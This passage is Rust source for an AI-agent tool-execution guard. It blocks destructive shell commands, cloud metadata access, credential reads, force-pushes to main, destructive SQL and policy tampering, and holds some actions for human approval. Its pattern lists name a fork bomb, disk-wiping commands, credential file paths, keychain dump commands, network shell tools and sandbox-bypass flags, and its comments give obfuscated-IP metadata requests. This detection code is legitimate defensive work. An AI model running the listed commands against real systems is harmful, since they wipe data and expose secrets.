//! Deterministic hard-deny and 4-wall exit guard for agent tool execution.
//!
//! Replaces the multi-tier LLM judge with a sub-millisecond deterministic check:
//! - Catastrophic hard-denies (destructive filesystem/disk wipes, cloud IMDS + obfuscated IPs,
//!   Docker socket, credential/keychain dumps, force-push to main/master, destructive SQL,
//!   policy tampering with symlink & existing-ancestor canonicalization).
//! - External A2A ChatTaint ceiling (hard-denies file writes, non-read-only shell, and shell
//!   egress; holds any other non-read-only action for human approval even in Bypass/YOLO).
//! - Organization egress posture (`Offline` and `AllowlistOnly` with multi-host/recipient
//!   extraction and wildcard `*.domain` matching).
//! - 4 structural exit walls enforced uniformly across ALL permission modes:
//!   1. External / public publish or send
//!   2. Production / destructive state changes & org/project apply
//!   3. Spending money / paid API / billing actions
//!   4. Access / auth / OS / human-only gates (OAuth, CAPTCHA, passkey, 2FA, Touch ID)
//! - Zone 1 (inside your org/workspace) passes immediately with zero LLM latency or taint loops.

use std::net::{IpAddr, Ipv4Addr};
use std::path::{Path, PathBuf};
use std::sync::Arc;

use serde_json::Value;
use sikemux_drivers::policy::{
    classify_shell_command_risk, EgressMode, OrgAutonomyPolicy, ShellCommandRisk,
};
use sikemux_drivers::server::chat::{permission, Respond};
use sikemux_fold::ChatEventKind;
use sikemux_wire::protocol::PermissionMode;
use uuid::Uuid;

use crate::cli::protocol::HarnessRequest;
use crate::server::chat::Chat;
use crate::server::chat_state::ChatParts;
use crate::server::parts::Parts;
use crate::server::plugins::Provided;
use crate::server::workspace_state::WorkspaceParts;
use crate::server::{egress_proxy, exec_policy, space, swarm_safety, Core};

/// Outcome of the deterministic hard-deny and 4-exit-wall check.
#[derive(Clone, Debug, PartialEq, Eq)]
pub(crate) enum CheckOutcome {
    Allow,
    HardDeny {
        category: &'static str,
        reason: String,
    },
    AlwaysHuman {
        category: &'static str,
        reason: String,
    },
}

/// What becomes of a harness call the deterministic guard did not hard-block.
#[derive(Clone, Debug, PartialEq, Eq)]
pub(crate) enum Gate {
    Open,
    /// The person decides on an approval card; holds why the guard left it to them.
    AskPerson(String),
}

/// Structured context passed to `evaluate_action`.
#[derive(Clone, Copy, Debug, Default)]
pub(crate) struct EvalContext<'a> {
    pub(crate) tool_kind: Option<&'a str>,
    pub(crate) params: Option<&'a Value>,
    pub(crate) policy: Option<&'a OrgAutonomyPolicy>,
    pub(crate) workspace_root: Option<&'a Path>,
    pub(crate) freeze_all: bool,
    pub(crate) external_chat: bool,
}

/// Evaluates an action against catastrophic hard-denies, org egress posture, `ExternalChatTaint`,
/// and the 4 structural exit walls.
pub(crate) fn evaluate_action(
    action: &str,
    target: &str,
    command: Option<&str>,
    summary_text: &str,
    ctx: EvalContext<'_>,
) -> CheckOutcome {
    if let Some((category, reason)) =
        match_hard_deny(action, target, command, ctx.params, ctx.workspace_root)
    {
        return CheckOutcome::HardDeny { category, reason };
    }

    if let Some(policy) = ctx.policy {
        if let Some((category, reason)) =
            check_egress_policy(action, target, command, ctx.params, policy)
        {
            return CheckOutcome::HardDeny { category, reason };
        }
    }

    if ctx.external_chat {
        if let Some(outcome) =
            check_external_chat_action(action, ctx.tool_kind, command, ctx.params)
        {
            return outcome;
        }
    }

    if ctx.freeze_all {
        return CheckOutcome::AlwaysHuman {
            category: "freeze_all",
            reason: "Global swarm freeze is active; human approval is required.".to_owned(),
        };
    }

    if let Some((category, reason)) =
        match_exit_wall(action, target, command, ctx.params, summary_text)
    {
        return CheckOutcome::AlwaysHuman { category, reason };
    }

    CheckOutcome::Allow
}

fn check_external_chat_action(
    action: &str,
    tool_kind: Option<&str>,
    command: Option<&str>,
    params: Option<&Value>,
) -> Option<CheckOutcome> {
    if is_file_write_action(action, tool_kind, params) {
        return Some(CheckOutcome::HardDeny {
            category: "external_chat_taint_write",
            reason: "Blocked by external A2A ChatTaint sandbox: file writes are hard-blocked during external peer turns."
                .to_owned(),
        });
    }
    if let Some(cmd) = command.map(str::trim).filter(|c| !c.is_empty()) {
        if space::taint::is_shell_network_egress(cmd) {
            return Some(CheckOutcome::HardDeny {
                category: "external_chat_taint_egress",
                reason: "Blocked by external A2A ChatTaint sandbox: outbound shell network egress is hard-blocked during external peer turns."
                    .to_owned(),
            });
        }
        let risk = classify_shell_command_risk(cmd);
        if risk > ShellCommandRisk::ReadOnly {
            return Some(CheckOutcome::HardDeny {
                category: "external_chat_taint_shell_cap",
                reason: format!(
                    "Blocked by external A2A ChatTaint sandbox: command requires {} shell risk, exceeding read_only ceiling.",
                    risk.as_str()
                ),
            });
        }
        return None;
    }
    if is_pure_read_only_action(action, tool_kind, params) {
        return None;
    }
    Some(CheckOutcome::AlwaysHuman {
        category: "external_chat_taint",
        reason: "External A2A session cannot auto-approve non-read-only actions; human approval is required."
            .to_owned(),
    })
}

fn is_file_write_action(action: &str, tool_kind: Option<&str>, params: Option<&Value>) -> bool {
    if let Some(kind) = tool_kind {
        let lower = kind.trim().to_ascii_lowercase();
        if matches!(
            lower.as_str(),
            "edit" | "write" | "delete" | "move" | "file_write" | "create" | "patch"
        ) {
            return true;
        }
    }
    let lower = action.trim().to_ascii_lowercase();
    if matches!(
        lower.as_str(),
        "write"
            | "edit"
            | "multiedit"
            | "multi_edit"
            | "notebookedit"
            | "write_file"
            | "edit_file"
            | "write_to_file"
            | "replace_file_content"
            | "multi_replace_file_content"
            | "apply_patch"
            | "create_file"
            | "delete_file"
            | "file_write"
            | "doc.write"
    ) || lower.contains("write_file")
        || lower.contains("edit_file")
        || lower.contains("apply_patch")
    {
        return true;
    }
    if let Some(map) = params.and_then(Value::as_object) {
        let has_path = map.contains_key("path")
            || map.contains_key("file_path")
            || map.contains_key("TargetFile");
        let has_mutation = map.contains_key("content")
            || map.contains_key("Content")
            || map.contains_key("CodeContent")
            || map.contains_key("new_string")
            || map.contains_key("old_string")
            || map.contains_key("edits")
            || map.contains_key("Edits")
            || map.contains_key("Replacement")
            || map.contains_key("patch");
        if has_path && has_mutation {
            return true;
        }
    }
    false
}

fn is_pure_read_only_action(action: &str, tool_kind: Option<&str>, params: Option<&Value>) -> bool {
    if let Some(kind) = tool_kind {
        let lower = kind.trim().to_ascii_lowercase();
        if matches!(lower.as_str(), "read" | "search" | "fetch_local") {
            return true;
        }
    }
    let lower = action.trim().to_ascii_lowercase();
    if matches!(
        lower.as_str(),
        "read"
            | "read_file"
            | "view_file"
            | "view_file_outline"
            | "view_code_item"
            | "grep"
            | "grep_search"
            | "rg"
            | "glob"
            | "find_by_name"
            | "list_dir"
            | "ls"
            | "search"
    ) {
        return true;
    }
    let _ = params;
    false
}

pub(crate) fn match_hard_deny(
    action: &str,
    target: &str,
    command: Option<&str>,
    params: Option<&Value>,
    workspace_root: Option<&Path>,
) -> Option<(&'static str, String)> {
    let combined = format!("{action} {target} {}", command.unwrap_or_default());
    let lower = combined.to_ascii_lowercase();

    // 1. Cloud IMDS, obfuscated IP literals, and container escape endpoints.
    if is_cloud_imds_or_obfuscated(&lower, target, command, params) {
        return Some((
            "cloud_imds",
            "Blocked access to cloud instance metadata service (IMDS) or obfuscated IP literal."
                .to_owned(),
        ));
    }
    if lower.contains("/var/run/docker.sock") || lower.contains("docker.sock") {
        return Some((
            "docker_socket",
            "Blocked access to Docker daemon socket.".to_owned(),
        ));
    }

    // 2. Destructive filesystem, raw-disk, and host-shutdown commands.
    if is_destructive_shell(target, command, &lower) {
        return Some((
            "destructive_shell",
            "Blocked destructive filesystem, raw-disk, or host-shutdown command.".to_owned(),
        ));
    }

    // 3. Force-pushing to protected main/master branches.
    if is_force_push_main(action, target, command, params) {
        return Some((
            "force_push_main",
            "Blocked force-push to main/master branch.".to_owned(),
        ));
    }

    // 4. Credential, SSH/AWS/GPG/Kube, Keychain/Vault dumps.
    if is_credential_dump(&lower) {
        return Some((
            "credential_access",
            "Blocked access to credentials, private keys, or secret stores.".to_owned(),
        ));
    }

    // 5. Modifying Sikemux/EE policy files (including symlinks & ancestors) or disabling sandbox.
    if is_policy_tamper(&lower, target, command, workspace_root) {
        return Some((
            "policy_tamper",
            "Blocked modification of Sikemux/EE policy files or sandbox disabling flags."
                .to_owned(),
        ));
    }

    // 6. Destructive database operations (DROP / TRUNCATE / unbounded or tautological DELETE).
    let params_sql_destructive = params.is_some_and(|p| {
        ["sql", "query", "statement"]
            .into_iter()
            .filter_map(|k| p.get(k).and_then(Value::as_str))
            .any(|s| is_destructive_sql(&s.to_ascii_lowercase()))
    });
    if is_destructive_sql(&target.to_ascii_lowercase())
        || command.is_some_and(|cmd| is_destructive_sql(&cmd.to_ascii_lowercase()))
        || params_sql_destructive
    {
        return Some((
            "destructive_database",
            "Blocked destructive database operation (DROP/TRUNCATE/unbounded DELETE).".to_owned(),
        ));
    }

    None
}

fn is_cloud_imds_or_obfuscated(
    lower: &str,
    target: &str,
    command: Option<&str>,
    params: Option<&Value>,
) -> bool {
    const IMDS_LITERALS: &[&str] = &[
        "169.254.169.254",
        "169.254.170.2",
        "100.100.100.200",
        "fd00:ec2::254",
        "metadata.google.internal",
        "metadata.goog",
        "metadata.azure.internal",
        "instance-data",
    ];
    if IMDS_LITERALS.iter().any(|needle| lower.contains(needle)) {
        return true;
    }

    let mut texts: Vec<&str> = Vec::new();
    if !target.trim().is_empty() {
        texts.push(target);
    }
    if let Some(cmd) = command {
        texts.push(cmd);
    }
    if let Some(url) = params.and_then(|p| p.get("url")).and_then(Value::as_str) {
        texts.push(url);
    }
    if let Some(script) = params.and_then(|p| p.get("script")).and_then(Value::as_str) {
        texts.push(script);
    }
    if let Some(script) = params
        .and_then(|p| p.pointer("/waitFor/script"))
        .and_then(Value::as_str)
    {
        texts.push(script);
    }

    for text in texts {
        let text_lower = text.to_ascii_lowercase();
        if IMDS_LITERALS
            .iter()
            .any(|needle| text_lower.contains(needle))
            || text_contains_imds_or_obfuscated_host(text)
        {
            return true;
        }
    }
    false
}

fn text_contains_imds_or_obfuscated_host(text: &str) -> bool {
    // 1. Inspect every explicit URL literal (`scheme://...`).
    for url_str in extract_url_literals(text) {
        if url_targets_imds_or_obfuscated(&url_str) {
            return true;
        }
    }

    // 2. Inspect any bracketed IPv6 literal (`[::ffff:169.254.169.254]`, `[fd00:ec2::254]`, etc.).
    let mut rest = text;
    while let Some((_, after_open)) = rest.split_once('[') {
        let Some((inside, after_close)) = after_open.split_once(']') else {
            break;
        };
        if let Ok(ip) = inside.trim().parse::<IpAddr>() {
            if is_hard_deny_imds_ip(ip) {
                return true;
            }
        }
        rest = after_close;
    }

    // 3. Inspect bare host tokens in shell network commands (e.g. `curl 2852039166`,
    //    `curl 0xa9fea9fe`, `wget 0251.0376.0251.0376`, `curl 169.254.43518`).
    for seg in split_shell_segments(text) {
        let tokens = tokenize_shell_segment(&seg);
        let Some((bin, args)) = command_binary_and_args(&tokens) else {
            continue;
        };
        if !is_network_client_binary(bin) {
            continue;
        }
        let mut skip_next = false;
        for tok in args {
            if skip_next {
                skip_next = false;
                continue;
            }
            if tok.starts_with('-') {
                if matches!(
                    tok.as_str(),
                    "-H" | "--header"
                        | "-d"
                        | "--data"
                        | "--data-raw"
                        | "-o"
                        | "--output"
                        | "-m"
                        | "--max-time"
                        | "--connect-timeout"
                        | "-p"
                        | "--port"
                        | "-w"
                        | "-u"
                        | "--user"
                        | "-A"
                        | "--user-agent"
                        | "-X"
                        | "--request"
                ) {
                    skip_next = true;
                }
                continue;
            }
            let host = extract_bare_host_from_token(tok);
            if host.is_empty() {
                continue;
            }
            if is_obfuscated_network_host(&host) {
                return true;
            }
            if let Ok(ip) = host.parse::<IpAddr>() {
                if is_hard_deny_imds_ip(ip) {
                    return true;
                }
            }
        }
    }
    false
}

fn url_targets_imds_or_obfuscated(raw_url: &str) -> bool {
    let trimmed = raw_url.trim();
    if let Some((_, after_scheme)) = trimmed.split_once("://") {
        let authority = after_scheme
            .split(['/', '?', '#'])
            .next()
            .unwrap_or_default();
        let host_port = authority.rsplit_once('@').map_or(authority, |(_, h)| h);
        let raw_host = if host_port.starts_with('[') {
            host_port
                .split_once(']')
                .map_or(host_port, |(h, _)| h)
                .trim_start_matches('[')
        } else {
            host_port.split(':').next().unwrap_or_default()
        };
        if egress_proxy::is_obfuscated_ip_literal(raw_host) {
            return true;
        }
        if let Ok(ip) = raw_host.parse::<IpAddr>() {
            if is_hard_deny_imds_ip(ip) {
                return true;
            }
        }
    }
    if let Ok(parsed) = url::Url::parse(trimmed) {
        if let Some(host_str) = parsed.host_str() {
            let norm = egress_proxy::normalize_host(host_str);
            if matches!(
                norm.as_str(),
                "169.254.169.254"
                    | "169.254.170.2"
                    | "100.100.100.200"
                    | "fd00:ec2::254"
                    | "metadata.google.internal"
                    | "metadata.goog"
                    | "metadata.azure.internal"
                    | "instance-data"
            ) {
                return true;
            }
            if let Ok(ip) = norm.parse::<IpAddr>() {
                if is_hard_deny_imds_ip(ip) {
                    return true;
                }
            }
        }
    }
    false
}

/// Checks whether `ip` is a cloud IMDS, link-local, Alibaba metadata, IPv4-mapped IPv6,
/// NAT64, or IPv6 ULA metadata address via `egress_proxy::blocked_ip_reason`, while allowing
/// plain loopback (`127.0.0.1`, `::1`) and ordinary RFC 1918 LAN dev servers.
fn is_hard_deny_imds_ip(ip: IpAddr) -> bool {
    match ip {
        IpAddr::V4(v4) => {
            if v4 == Ipv4Addr::new(100, 100, 100, 200) {
                return true;
            }
            let [a, b, _, _] = v4.octets();
            if a == 169 && b == 254 {
                return egress_proxy::blocked_ip_reason(ip).is_some();
            }
            false
        }
        IpAddr::V6(v6) => {
            if v6.is_loopback() {
                return false;
            }
            let [s0, s1, s2, s3, s4, s5, _, _] = v6.segments();
            // AWS IPv6 IMDS (`fd00:ec2::254`), IPv4-mapped (`::ffff:0:0/96`),
            // IPv4-translated (`::ffff:0:0:0/96`), NAT64 (`64:ff9b::/96`), 6to4 (`2002::/16`).
            let is_imds_or_embedded = (s0 == 0xfd00 && s1 == 0x0ec2)
                || (s0 == 0 && s1 == 0 && s2 == 0 && s3 == 0 && s4 == 0 && s5 == 0xffff)
                || (s0 == 0 && s1 == 0 && s2 == 0 && s3 == 0 && s4 == 0xffff && s5 == 0)
                || (s0 == 0x0064 && s1 == 0xff9b)
                || s0 == 0x2002;
            is_imds_or_embedded && egress_proxy::blocked_ip_reason(ip).is_some()
        }
    }
}

fn is_obfuscated_network_host(host: &str) -> bool {
    if !egress_proxy::is_obfuscated_ip_literal(host) {
        return false;
    }
    // Avoid false-positives on small bare integers like port numbers (`80`, `443`, `8080`).
    if host.chars().all(|c| c.is_ascii_digit()) {
        return host.parse::<u32>().is_ok_and(|n| n > 65_535);
    }
    true
}

fn is_network_client_binary(bin: &str) -> bool {
    matches!(
        bin,
        "curl"
            | "wget"
            | "nc"
            | "netcat"
            | "ncat"
            | "socat"
            | "http"
            | "xh"
            | "telnet"
            | "ftp"
            | "ssh"
            | "scp"
            | "sftp"
            | "rsync"
            | "dig"
            | "nslookup"
            | "host"
            | "ping"
            | "ping6"
            | "python"
            | "python3"
            | "node"
            | "ruby"
            | "perl"
    )
}

fn is_destructive_shell(target: &str, command: Option<&str>, lower: &str) -> bool {
    let collapsed = collapse_whitespace_and_strip_quotes(lower);
    const PATTERNS: &[&str] = &[
        "mkfs.",
        "mkfs ",
        "wipefs ",
        "fdisk ",
        "parted ",
        ":(){ :|:& };:",
        "chmod -r 777 /",
        "chown -r /",
    ];
    if PATTERNS.iter().any(|p| collapsed.contains(p)) {
        return true;
    }
    if command.is_some_and(is_destructive_rm) || is_destructive_rm(target) {
        return true;
    }
    if collapsed
        .split(|c: char| c.is_ascii_whitespace() || matches!(c, ';' | '&' | '|'))
        .any(|tok| matches!(tok, "shutdown" | "reboot" | "poweroff"))
    {
        return true;
    }
    if collapsed.contains("dd ") && collapsed.contains("of=/dev/") {
        return true;
    }
    collapsed.contains("> /dev/sd")
        || collapsed.contains(">/dev/sd")
        || collapsed.contains("> /dev/nvme")
        || collapsed.contains(">/dev/nvme")
        || collapsed.contains("> /dev/disk")
        || collapsed.contains(">/dev/disk")
}

fn is_destructive_rm(command: &str) -> bool {
    let home_dir = std::env::var("HOME")
        .ok()
        .map(|h| h.trim_end_matches('/').to_ascii_lowercase())
        .filter(|h| !h.is_empty());

    for seg in split_shell_segments(command) {
        let tokens = tokenize_shell_segment(&seg);
        let Some((bin, args)) = command_binary_and_args(&tokens) else {
            continue;
        };
        if bin != "rm" {
            continue;
        }
        let mut has_recursive = false;
        let mut has_force = false;
        let mut end_of_flags = false;
        let mut targets: Vec<&str> = Vec::new();
        for tok in args {
            if !end_of_flags && tok == "--" {
                end_of_flags = true;
                continue;
            }
            if !end_of_flags && tok.starts_with("--") {
                if tok == "--recursive" {
                    has_recursive = true;
                } else if tok == "--force" {
                    has_force = true;
                }
                continue;
            }
            if !end_of_flags && tok.starts_with('-') && tok.len() > 1 {
                for ch in tok.chars().skip(1) {
                    if ch == 'r' || ch == 'R' {
                        has_recursive = true;
                    } else if ch == 'f' {
                        has_force = true;
                    }
                }
                continue;
            }
            targets.push(tok.as_str());
        }
        if !has_recursive {
            continue;
        }
        for target in targets {
            let norm = normalize_rm_target(target);
            let is_catastrophic_target = matches!(
                norm.as_str(),
                "/" | "/*" | "~" | "~/*" | "$home" | "${home}" | "$home/*" | "${home}/*"
            ) || home_dir
                .as_deref()
                .is_some_and(|h| norm == h || norm == format!("{h}/*"));
            if is_catastrophic_target && (has_force || norm == "/" || norm == "/*") {
                return true;
            }
        }
    }
    false
}

fn normalize_rm_target(raw: &str) -> String {
    let lower = raw.trim().to_ascii_lowercase();
    if lower == "/" || lower.chars().all(|c| c == '/') && !lower.is_empty() {
        return "/".to_owned();
    }
    let trimmed = lower.trim_end_matches('/');
    if trimmed.is_empty() {
        "/".to_owned()
    } else {
        trimmed.to_owned()
    }
}

fn is_force_push_main(
    action: &str,
    target: &str,
    command: Option<&str>,
    params: Option<&Value>,
) -> bool {
    if action == "git.push.force"
        || (action == "git.commit"
            && params
                .and_then(|p| p.get("force"))
                .and_then(Value::as_bool)
                .unwrap_or(false))
    {
        let branch = params
            .and_then(|p| p.get("branch").or_else(|| p.get("ref")))
            .and_then(Value::as_str)
            .unwrap_or(target)
            .to_ascii_lowercase();
        if branch
            .split(|c: char| c.is_ascii_whitespace() || matches!(c, ':' | '/' | '+'))
            .any(|tok| matches!(tok, "main" | "master"))
        {
            return true;
        }
    }
    let text = command.unwrap_or(target);
    for seg in split_shell_segments(text) {
        let tokens = tokenize_shell_segment(&seg);
        if let Some(push) = parse_git_push(&tokens) {
            if push.is_force && push.targets_main_or_master {
                return true;
            }
            if push.has_forced_main_refspec {
                return true;
            }
        }
    }
    false
}

#[derive(Debug, Default)]
struct ParsedGitPush {
    is_force: bool,
    targets_main_or_master: bool,
    has_forced_main_refspec: bool,
    has_any_forced_refspec: bool,
}

/// Returns `(subcommand, rest_of_args)` for a `git` invocation, skipping global flags and
/// their value arguments (`-C <dir>`, `-c <k=v>`, `--git-dir <d>`, `--work-tree <d>`, etc.).
pub(crate) fn git_subcommand_and_args(args: &[String]) -> Option<(&str, &[String])> {
    let mut i = 0usize;
    while let Some(tok) = args.get(i) {
        if tok == "--" {
            break;
        }
        if tok.starts_with('-') {
            if matches!(
                tok.as_str(),
                "-C" | "-c"
                    | "--git-dir"
                    | "--work-tree"
                    | "--namespace"
                    | "--super-prefix"
                    | "--config-env"
                    | "--exec-path"
            ) {
                i += 2;
            } else {
                i += 1;
            }
            continue;
        }
        return Some((tok.as_str(), args.get(i + 1..).unwrap_or_default()));
    }
    None
}

pub(crate) fn git_subcommand(args: &[String]) -> Option<&str> {
    git_subcommand_and_args(args).map(|(sub, _)| sub)
}

fn parse_git_push(tokens: &[String]) -> Option<ParsedGitPush> {
    let (bin, args) = command_binary_and_args(tokens)?;
    if bin != "git" {
        return None;
    }
    let (subcmd, push_args) = git_subcommand_and_args(args)?;
    if subcmd != "push" {
        return None;
    }

    let mut out = ParsedGitPush::default();
    let mut positionals: Vec<&str> = Vec::new();
    let mut skip_next = false;
    for tok in push_args {
        if skip_next {
            skip_next = false;
            continue;
        }
        let lower = tok.to_ascii_lowercase();
        if lower == "--force"
            || lower == "--force-with-lease"
            || lower.starts_with("--force-with-lease=")
            || lower == "--force-if-includes"
        {
            out.is_force = true;
            continue;
        }
        if lower.starts_with("--") {
            if matches!(
                lower.as_str(),
                "--repo" | "--receive-pack" | "--exec" | "--push-option"
            ) {
                skip_next = true;
            }
            continue;
        }
        if lower.starts_with('-') && lower.len() > 1 {
            if matches!(lower.as_str(), "-o") {
                skip_next = true;
                continue;
            }
            if lower.chars().skip(1).any(|c| c == 'f') {
                out.is_force = true;
            }
            continue;
        }
        positionals.push(tok.as_str());
    }

    // First positional is usually the remote name unless it itself looks like a refspec (`+` or `:`).
    let refspecs: &[&str] = match positionals.as_slice() {
        [] => &[],
        [only] => {
            if only.starts_with('+') || only.contains(':') || is_main_ref_name(only) {
                positionals.as_slice()
            } else {
                &[]
            }
        }
        [first, rest @ ..] => {
            if first.starts_with('+') || first.contains(':') {
                positionals.as_slice()
            } else {
                rest
            }
        }
    };

    for raw_ref in refspecs {
        let (leading_plus, body) = match raw_ref.strip_prefix('+') {
            Some(rest) => (true, rest),
            None => (false, *raw_ref),
        };
        let dst_raw = body.split_once(':').map_or(body, |(_, dst)| dst);
        let (dst_plus, dst_clean) = match dst_raw.strip_prefix('+') {
            Some(rest) => (true, rest),
            None => (false, dst_raw),
        };
        let forced_refspec = leading_plus || dst_plus;
        if forced_refspec {
            out.has_any_forced_refspec = true;
        }
        if is_main_ref_name(dst_clean) {
            out.targets_main_or_master = true;
            if forced_refspec {
                out.has_forced_main_refspec = true;
            }
        }
    }

    Some(out)
}

fn is_main_ref_name(raw: &str) -> bool {
    let lower = raw.trim().to_ascii_lowercase();
    let stripped = lower
        .strip_prefix("refs/heads/")
        .or_else(|| lower.strip_prefix("refs/remotes/origin/"))
        .unwrap_or(&lower);
    matches!(stripped, "main" | "master")
}

fn is_credential_dump(lower: &str) -> bool {
    const PATTERNS: &[&str] = &[
        "~/.ssh",
        "/.ssh/",
        "id_rsa",
        "id_ed25519",
        "~/.aws",
        "/.aws/",
        "~/.gnupg",
        "/.gnupg/",
        "~/.kube",
        "/.kube/",
        "~/.netrc",
        "/.netrc",
        "~/.docker/config.json",
        "/.docker/config.json",
        "/etc/shadow",
        "security dump-keychain",
        "security find-generic-password",
        "security find-internet-password",
        "secret-tool lookup",
        "op read ",
        "vault kv get",
        "printenv",
    ];
    PATTERNS.iter().any(|p| lower.contains(p))
}

fn is_policy_or_sandbox_tamper(lower: &str) -> bool {
    const PATTERNS: &[&str] = &[
        "autonomy-policy",
        "org-policy.json",
        ".sikemux/policy",
        "sikemux-policy",
        "action-mandates",
        "action-mandate-ledger",
        "summary-egress-policies",
        "--disable-sandbox",
        "--dangerously-skip-permissions",
        "danger-full-access",
        "--no-sandbox",
    ];
    PATTERNS.iter().any(|p| lower.contains(p))
}

fn is_policy_tamper(
    lower: &str,
    target: &str,
    command: Option<&str>,
    workspace_root: Option<&Path>,
) -> bool {
    if is_policy_or_sandbox_tamper(lower) {
        return true;
    }
    let trimmed = target.trim();
    if !trimmed.is_empty() && resolves_to_policy_tamper_path(trimmed, workspace_root) {
        return true;
    }
    if let Some(cmd) = command {
        let cmd_lower = cmd.to_ascii_lowercase();
        if shell_command_may_modify_files(&cmd_lower)
            && shell_tokens_tamper_policy(cmd, workspace_root)
        {
            return true;
        }
    }
    false
}

fn shell_command_may_modify_files(lower: &str) -> bool {
    if lower.contains('>') {
        return true;
    }
    const WRITE_TOKENS: &[&str] = &[
        "tee", "cp", "mv", "rm", "unlink", "truncate", "dd", "sed", "awk", "perl", "python",
        "python3", "node", "ruby", "chmod", "chown", "ln", "install", "patch", "touch", "sh",
        "bash", "zsh", "env", "xargs", "rsync", "curl", "wget",
    ];
    lower
        .split(|c: char| {
            c.is_ascii_whitespace() || matches!(c, ';' | '|' | '&' | '(' | ')' | '=' | '/' | '\\')
        })
        .any(|tok| WRITE_TOKENS.contains(&tok))
}

fn shell_tokens_tamper_policy(command: &str, workspace_root: Option<&Path>) -> bool {
    // Split on whitespace AND shell redirect/control operators so `echo '{}'>./cfg` and
    // `cp evil ./cfg` both expose `./cfg` for canonicalization against `workspace_root`.
    for raw_tok in command.split(|c: char| {
        c.is_ascii_whitespace() || matches!(c, ';' | '|' | '&' | '(' | ')' | '<' | '>' | '`')
    }) {
        let cleaned = raw_tok
            .trim_matches(|c: char| matches!(c, '"' | '\'' | ','))
            .trim();
        if cleaned.is_empty() {
            continue;
        }
        if let Some((_, rhs)) = cleaned.split_once('=') {
            let rhs_clean = rhs.trim_matches(|c: char| matches!(c, '"' | '\'' | ','));
            if !rhs_clean.is_empty() && resolves_to_policy_tamper_path(rhs_clean, workspace_root) {
                return true;
            }
        }
        if cleaned.starts_with('-') {
            if !cleaned.starts_with("--") && cleaned.len() > 2 {
                let bytes = cleaned.as_bytes();
                let mut pos = 1usize;
                while pos < bytes.len()
                    && pos <= 16
                    && bytes.get(pos).is_some_and(u8::is_ascii_alphanumeric)
                {
                    pos += 1;
                    if let Some(attached) = cleaned.get(pos..) {
                        let attached_clean =
                            attached.trim_matches(|c: char| matches!(c, '"' | '\'' | ','));
                        if !attached_clean.is_empty()
                            && resolves_to_policy_tamper_path(attached_clean, workspace_root)
                        {
                            return true;
                        }
                    }
                }
            }
            continue;
        }
        if resolves_to_policy_tamper_path(cleaned, workspace_root) {
            return true;
        }
    }
    false
}

fn resolves_to_policy_tamper_path(raw: &str, workspace_root: Option<&Path>) -> bool {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return false;
    }
    if is_policy_or_sandbox_tamper(&trimmed.to_ascii_lowercase()) {
        return true;
    }
    let expanded = if let Some(rest) = trimmed.strip_prefix("~/") {
        std::env::var_os("HOME")
            .map(|h| PathBuf::from(h).join(rest))
            .unwrap_or_else(|| PathBuf::from(trimmed))
    } else {
        let p = Path::new(trimmed);
        if p.is_absolute() {
            p.to_path_buf()
        } else if let Some(root) = workspace_root {
            root.join(p)
        } else {
            p.to_path_buf()
        }
    };
    if is_policy_or_sandbox_tamper(&expanded.to_string_lossy().to_ascii_lowercase()) {
        return true;
    }
    if let Ok(canon) = sikemux_process::files::real_path(&expanded) {
        if is_policy_or_sandbox_tamper(&canon.to_string_lossy().to_ascii_lowercase())
            || is_policy_data_dir(&canon)
        {
            return true;
        }
    } else {
        // Canonicalize the nearest existing ancestor so writes into a symlinked directory
        // pointing at `.sikemux/` or an org policy directory are blocked before file creation.
        for ancestor in expanded.ancestors().skip(1).take(8) {
            if ancestor.as_os_str().is_empty() {
                break;
            }
            if let Ok(canon_ancestor) = sikemux_process::files::real_path(ancestor) {
                if is_policy_data_dir(&canon_ancestor) {
                    return true;
                }
                let joined = match expanded.file_name() {
                    Some(name) => canon_ancestor.join(name),
                    None => canon_ancestor,
                };
                if is_policy_or_sandbox_tamper(&joined.to_string_lossy().to_ascii_lowercase()) {
                    return true;
                }
                break;
            }
        }
    }
    false
}

fn is_policy_data_dir(canon: &Path) -> bool {
    if !canon.is_dir() {
        return false;
    }
    if canon
        .file_name()
        .is_some_and(|name| name.eq_ignore_ascii_case(".sikemux"))
    {
        return true;
    }
    let lower = canon.to_string_lossy().to_ascii_lowercase();
    if lower.contains("com.nodelike.sikemux")
        || lower.ends_with("/.sikemux")
        || lower.ends_with("\\.sikemux")
    {
        return true;
    }
    [
        "action-mandates.json",
        "action-mandate-ledger.json",
        "summary-egress-policies.json",
        "org-policy.json",
        "autonomy-policy.json",
    ]
    .iter()
    .any(|name| canon.join(name).exists())
}

fn is_destructive_sql(lower: &str) -> bool {
    let collapsed = collapse_whitespace(lower);
    if collapsed.contains("drop database")
        || collapsed.contains("drop table")
        || collapsed.contains("truncate table")
    {
        return true;
    }
    for stmt in collapsed.split(';') {
        let mut rest = stmt;
        while let Some((_, after_delete)) = rest.split_once("delete from ") {
            let Some((_, where_clause)) = after_delete.split_once(" where ") else {
                return true;
            };
            if is_trivial_where_clause(where_clause) {
                return true;
            }
            rest = where_clause;
        }
    }
    false
}

fn is_trivial_where_clause(clause: &str) -> bool {
    let mut stmt = clause.split(';').next().unwrap_or(clause).trim();
    for sep in [
        " returning ",
        " order by ",
        " limit ",
        " && ",
        " || ",
        " | ",
    ] {
        if let Some((head, _)) = stmt.split_once(sep) {
            stmt = head.trim();
        }
    }
    // Strip an unmatched trailing shell quote (e.g. `psql -c "DELETE FROM t WHERE true"`).
    for q in ['"', '\''] {
        if stmt.chars().filter(|&c| c == q).count() % 2 == 1 {
            if let Some(stripped) = stmt.strip_suffix(q) {
                stmt = stripped.trim_end();
            }
        }
    }
    let compact: String = stmt
        .chars()
        .filter(|c| !c.is_ascii_whitespace() && !matches!(c, '(' | ')'))
        .collect();
    matches!(
        compact.as_str(),
        "true"
            | "1"
            | "1=1"
            | "0=0"
            | "2=2"
            | "1!=0"
            | "1<>0"
            | "notfalse"
            | "'1'='1'"
            | "'a'='a'"
            | "\"a\"=\"a\""
            | "\"1\"=\"1\""
    )
}

fn check_egress_policy(
    action: &str,
    target: &str,
    command: Option<&str>,
    params: Option<&Value>,
    policy: &OrgAutonomyPolicy,
) -> Option<(&'static str, String)> {
    let is_git_push = action == "git.commit"
        && (params
            .and_then(|p| p.get("push"))
            .and_then(Value::as_bool)
            .unwrap_or(false)
            || params
                .and_then(|p| p.get("force"))
                .and_then(Value::as_bool)
                .unwrap_or(false));
    let is_page_share = action == "page.share"
        && !params
            .and_then(|p| p.get("stop"))
            .and_then(Value::as_bool)
            .unwrap_or(false);
    let is_offline_only_tool = action == "plugins.call"
        || action.starts_with("request.")
        || is_page_share
        || is_git_push
        || action == "microsoft.calendar.create";
